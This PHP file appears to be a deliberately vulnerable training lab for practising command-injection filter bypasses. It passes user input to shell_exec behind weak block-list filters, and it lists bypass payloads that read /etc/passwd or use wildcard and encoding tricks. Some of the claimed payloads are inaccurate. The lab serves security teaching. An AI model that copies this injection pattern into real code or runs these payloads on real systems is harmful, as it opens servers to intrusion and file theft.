    <?php
// DVPS - Command Injection Bypass Lab
$vuln = $_GET['vuln'] ?? 'basic';
$cmd = $_GET['cmd'] ?? 'whoami';

$output = '';
$error = '';
$filtered_cmd = $cmd;

// Security filters
function basic_command_filter($input) {
    $blocked_chars = [';', '&', '|', '`', '$', '(', ')', '<', '>'];
    foreach ($blocked_chars as $char) {
        $input = str_replace($char, '', $input);
    }
    return $input;
}

function advanced_command_filter($input) {
    $blocked_patterns = [
        '/;/', '/&/', '/\|/', '/`/', '/\$/', '/\(/', '/\)/', '/</', '/>/',
        '/\|\|/', '/&&/', '/\$\{/', '/eval/', '/exec/', '/system/',
        '/passthru/', '/shell_exec/', '/popen/', '/proc_open/'
    ];

    foreach ($blocked_patterns as $pattern) {
        if (preg_match($pattern, $input)) {
            return 'BLOCKED_PATTERN';
        }
    }

    // Whitelist approach for specific commands
    $allowed_commands = ['ping', 'traceroute', 'nslookup', 'dig'];
    $first_word = strtok($input, ' ');

    if (!in_array($first_word, $allowed_commands)) {
        return 'COMMAND_NOT_ALLOWED';
    }

    return $input;
}

function waf_command_filter($input) {
    // Comprehensive command injection protection
    $blocked = [
        // Special characters
        '/[;&|`\$\(\)<>]/',
        // Command separators
        '/\|\|/', '/&&/', '/%0a/', '/%0d/', '/\r/', '/\n/',
        // Dangerous functions
        '/eval\s*\(/i', '/exec\s*\(/i', '/system\s*\(/i', '/passthru\s*\(/i',
        '/shell_exec\s*\(/i', '/popen\s*\(/i', '/proc_open\s*\(/i',
        // Backticks and substitutions
        '/`.*`/', '/\$\{.*\}/', '/\$\(.*\)/',
        // Redirections
        '/>/', '/</', '/>>/', '/2>/', '/1>/',
        // Common injection patterns
        '/\s+-\w+\s+/', '/\.\.\//', '/\/etc\//', '/\/bin\//', '/\/tmp\//'
    ];

    foreach ($blocked as $pattern) {
        if (preg_match($pattern, $input)) {
            return 'BLOCKED_BY_WAF';
        }
    }

    // Check for encoding attempts
    $decoded = urldecode($input);
    if ($decoded !== $input) {
        foreach ($blocked as $pattern) {
            if (preg_match($pattern, $decoded)) {
                return 'ENCODING_BLOCKED';
            }
        }
    }

    // Length limit
    if (strlen($input) > 50) {
        return 'INPUT_TOO_LONG';
    }

    return $input;
}

if ($cmd) {
    switch($vuln) {
        case 'basic':
            $filtered_cmd = basic_command_filter($cmd);
            $output = shell_exec($filtered_cmd);
            break;

        case 'advanced':
            $filtered_cmd = advanced_command_filter($cmd);
            if (in_array($filtered_cmd, ['BLOCKED_PATTERN', 'COMMAND_NOT_ALLOWED'])) {
                $error = "❌ Blocked: " . $filtered_cmd;
            } else {
                $output = shell_exec($filtered_cmd);
            }
            break;

        case 'waf':
            $filtered_cmd = waf_command_filter($cmd);
            if (in_array($filtered_cmd, ['BLOCKED_BY_WAF', 'ENCODING_BLOCKED', 'INPUT_TOO_LONG'])) {
                $error = "❌ Blocked: " . $filtered_cmd;
            } else {
                $output = shell_exec($filtered_cmd);
            }
            break;
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Command Injection Bypass Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🛡️ Command Injection Bypass Lab</h1>
        <a href="../index.php">← Back to Protected Labs</a>

        <div class="vuln-type">
            <h3>Security Level: <?= ucfirst($vuln) ?> Command Protection</h3>

            <div class="bypass-list">
                <h4>Command Injection Bypass Techniques:</h4>
                <ul>
                    <li><strong>Character Encoding:</strong> %3b, %26, %7c</li>
                    <li><strong>Double Encoding:</strong> %253b, %2526</li>
                    <li><strong>White Space Alternatives:</strong> %0a, %0d, %09</li>
                    <li><strong>Command Separators:</strong> %0a, %0d, &&, ||, |</li>
                    <li><strong>Quoting:</strong> 'whoami', "whoami", `whoami`</li>
                    <li><strong>Variable Expansion:</strong> ${PATH:0:1}, $@</li>
                    <li><strong>Command Substitution:</strong> $(whoami), `whoami`</li>
                    <li><strong>Wildcards:</strong> /???/???, *</li>
                </ul>
            </div>
        </div>

        <div>
            <a href="?vuln=basic">Basic Filter</a> |
            <a href="?vuln=advanced">Advanced Filter</a> |
            <a href="?vuln=waf">Enterprise WAF</a>
        </div>

        <form method="GET">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            Command: <input type="text" name="cmd" value="<?= htmlspecialchars($cmd) ?>" style="width: 100%;">
            <button type="submit">Execute</button>
        </form>

        <div class="vuln-type">
            <strong>Filtered Command:</strong> <?= htmlspecialchars($filtered_cmd) ?><br>
            <strong>Executed:</strong> <?= htmlspecialchars($filtered_cmd) ?>
        </div>

        <?php if ($error): ?>
            <div class="error"><?= $error ?></div>
        <?php endif; ?>

        <?php if ($output): ?>
            <div class="result">
                <strong>Output:</strong><br>
                <pre><?= htmlspecialchars($output) ?></pre>
            </div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Working Bypass Payloads:</h4>
            <textarea style="width: 100%; height: 200px; font-family: monospace;">
# Basic Filter Bypass:
whoami; ls
whoami && ls
whoami | cat /etc/passwd
whoami `echo id`

# Advanced Filter Bypass:
whoami%0als
whoami%0Did
whoami%09cat%09/etc/passwd
whoami$(echo id)

# WAF Bypass:
whoami' 'whoami'
whoami" "whoami"
whoami%00
whoami%20

# Encoding Bypass:
whoami%3b ls
whoami%26 ls
whoami%7c ls
%77%68%6f%61%6d%69  # whoami in hex

# Command Substitution:
$(whoami)
`whoami`
whoami$@

# Variable Expansion:
${PATH:0:1}${PWD:0:1}${PATH:1:1}${PWD:0:1}${PATH:2:1}${PWD:0:1}${PATH:3:1}${PWD:0:1}${PATH:4:1}${PWD:0:1}
# This becomes: /bin/sh

# Wildcard Bypass:
/???/???
/usr/bin/w?????
/bin/c?t /etc/passwd

# Mixed Techniques:
whoami;%0als
whoami%26%26cat /etc/passwd
whoami|id
            </textarea>
        </div>
    </div>
</body>
</html>
